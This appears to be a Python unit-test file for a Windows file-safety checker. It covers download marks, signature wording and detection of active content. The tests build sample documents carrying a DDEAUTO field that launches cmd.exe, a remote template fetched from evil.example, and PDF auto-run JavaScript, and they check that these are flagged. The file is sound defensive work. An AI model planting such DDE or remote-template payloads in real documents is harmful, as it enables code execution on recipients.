"""'Is this file safe?' (blueprint 426): hash, Mark of the Web and signature wording; real signatures read on Windows."""
import hashlib
import os
import tempfile
import unittest

from pacman_ai.winapp import filecheck as F


class Pure(unittest.TestCase):
    def test_zone_keeps_only_the_domain(self):
        z = F.parse_zone("[ZoneTransfer]\r\nZoneId=3\r\nReferrerUrl=https://www.example.com/page?q=1\r\nHostUrl=https://dl.example.net/x/setup.exe?token=SECRET\r\n")
        self.assertEqual(z, {"zone": 3, "host": "dl.example.net", "referrer": "www.example.com"})
        self.assertNotIn("SECRET", str(z))

    def test_signer_name(self):
        self.assertEqual(F.signer_name('CN=Microsoft Corporation, O=Microsoft Corporation, L=Redmond, S=Washington, C=US'), "Microsoft Corporation")
        self.assertEqual(F.signer_name('CN="Contoso, Ltd.", O=Contoso'), "Contoso, Ltd.")

    def test_unsigned_download_warns(self):
        out = F.explain("setup.exe", 1000, "ab" * 32, {"zone": 3, "host": "dl.example.net", "referrer": ""}, {"status": "NotSigned"})
        self.assertIn("Came from the internet (dl.example.net)", out)
        self.assertIn("Be careful: this is an unsigned program/script and downloaded from the internet", out)
        self.assertNotIn("safe", out.lower().replace("unsafe", ""))

    def test_tampered_signature(self):
        out = F.explain("tool.dll", 10, "00" * 32, {"zone": None}, {"status": "HashMismatch", "signer": "CN=Contoso"})
        self.assertIn("BROKEN", out)
        self.assertIn("Be careful", out)

    def test_valid_signature_is_not_called_harmless(self):
        out = F.explain("app.exe", 10, "00" * 32, {"zone": 3, "host": "contoso.com"}, {"status": "Valid", "signer": "CN=Contoso"})
        self.assertIn("signed by Contoso - valid", out)
        self.assertIn("not that it's harmless", out)

    def test_plain_local_file(self):
        with tempfile.TemporaryDirectory() as d:
            p = os.path.join(d, "notes.txt")
            open(p, "wb").write(b"hello")
            out = F.check(p)
            self.assertIn(hashlib.sha256(b"hello").hexdigest(), out)
            self.assertIn("No download mark", out)
            self.assertIn("isn't a file", F.check(os.path.join(d, "missing.txt")))


def _zip(path, files):
    import zipfile
    with zipfile.ZipFile(path, "w") as z:
        for n, b in files.items():
            z.writestr(n, b)


class ActiveContent(unittest.TestCase):
    """Blueprint 365: macros, remote templates, DDE and PDF actions are found without opening the file in Office/a reader."""
    def setUp(self):
        self.d = tempfile.mkdtemp()
        self.addCleanup(__import__("shutil").rmtree, self.d, True)

    def p(self, name):
        return os.path.join(self.d, name)

    def test_clean_docx(self):
        _zip(self.p("a.docx"), {"word/document.xml": "<w:document><w:t>hello</w:t></w:document>",
                                "word/_rels/document.xml.rels": '<Relationship Type=".../hyperlink" Target="https://x.example" TargetMode="External"/>'})
        self.assertEqual(F.inspect(self.p("a.docx")), [])
        self.assertIn("Nothing alarming", F.check(self.p("a.docx")))

    def test_macro_remote_template_and_dde(self):
        _zip(self.p("invoice.docm"), {"word/vbaProject.bin": b"\x00", "word/document.xml": '<w:instrText xml:space="preserve"> DDEAUTO c:\\windows\\system32\\cmd.exe</w:instrText>',
                                      "word/_rels/settings.xml.rels": '<Relationship Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="http://evil.example/t.dotm" TargetMode="External"/>'})
        found = F.inspect(self.p("invoice.docm"))
        self.assertEqual(len(found), 3, found)
        out = F.check(self.p("invoice.docm"))
        self.assertIn("contains MACROS", out)
        self.assertIn("Be careful", out)

    def test_fake_office_file(self):
        open(self.p("report.xlsx"), "wb").write(b"MZ this is really a program")
        self.assertIn("isn't a valid Office file", F.inspect(self.p("report.xlsx"))[0])
        open(self.p("old.doc"), "wb").write(F.OLE_MAGIC + "Macros".encode("utf-16-le"))
        self.assertIn("MACROS", F.inspect(self.p("old.doc"))[0])

    def test_pdf_actions(self):
        open(self.p("a.pdf"), "wb").write(b"%PDF-1.7 1 0 obj << /OpenAction 2 0 R >> 2 0 obj << /S /JavaScript /JS (app.alert(1)) >>")
        self.assertEqual(F.inspect(self.p("a.pdf")), ["contains JavaScript", "runs that automatically when opened"])
        open(self.p("b.pdf"), "wb").write(b"%PDF-1.7 plain text")
        self.assertEqual(F.inspect(self.p("b.pdf")), [])


class ModulePath(unittest.TestCase):
    def test_run_json_filters_the_inherited_variable_whatever_its_case(self):
        import types
        from unittest import mock
        from pacman_ai.winapp import winps
        seen = {}
        fake = lambda argv, **kw: seen.update(kw["env"]) or types.SimpleNamespace(stdout="{}", stderr="", returncode=0)   # MOCK PowerShell
        with mock.patch.dict(os.environ, {"PSMODULEPATH": r"C:\Program Files\PowerShell\7\Modules;C:\WINDOWS\system32\WindowsPowerShell\v1.0\Modules"}):
            winps.run_json("x", {}, runner=fake)
        self.assertEqual(seen["PSMODULEPATH"], r"C:\WINDOWS\system32\WindowsPowerShell\v1.0\Modules")

    def test_pwsh7_module_folders_are_dropped_for_windows_powershell(self):
        from pacman_ai.winapp import winps
        v = (r"C:\Users\me\Documents\PowerShell\Modules;C:\Program Files\PowerShell\Modules;c:\program files\powershell\7\Modules;"
             r"C:\Program Files\WindowsPowerShell\Modules;C:\WINDOWS\system32\WindowsPowerShell\v1.0\Modules;C:\Modules\az")
        self.assertEqual(winps.windows_ps_module_path(v).split(";"),
                         [r"C:\Program Files\WindowsPowerShell\Modules", r"C:\WINDOWS\system32\WindowsPowerShell\v1.0\Modules", r"C:\Modules\az"])


@unittest.skipUnless(os.name == "nt", "reads real Authenticode signatures and NTFS streams")
class RealWindows(unittest.TestCase):
    def test_notepad_is_signed_by_microsoft(self):
        path = os.path.join(os.environ.get("SystemRoot", r"C:\Windows"), "System32", "notepad.exe")
        if not os.path.exists(path):
            path = os.path.join(os.environ.get("SystemRoot", r"C:\Windows"), "System32", "cmd.exe")
        out = F.check(path)
        self.assertRegex(out, r"Digitally signed by Microsoft[^\n]* - valid")

    def test_mark_of_the_web_is_read(self):
        with tempfile.TemporaryDirectory() as d:
            p = os.path.join(d, "fake-download.ps1")
            open(p, "w").write("Write-Output 'hi'\n")
            with open(p + ":Zone.Identifier", "w") as f:
                f.write("[ZoneTransfer]\nZoneId=3\nHostUrl=https://downloads.example.org/fake-download.ps1\n")
            out = F.check(p)
            self.assertIn("Came from the internet (downloads.example.org)", out)
            self.assertIn("Not digitally signed", out)
            self.assertIn("Be careful", out)


if __name__ == "__main__":
    unittest.main()
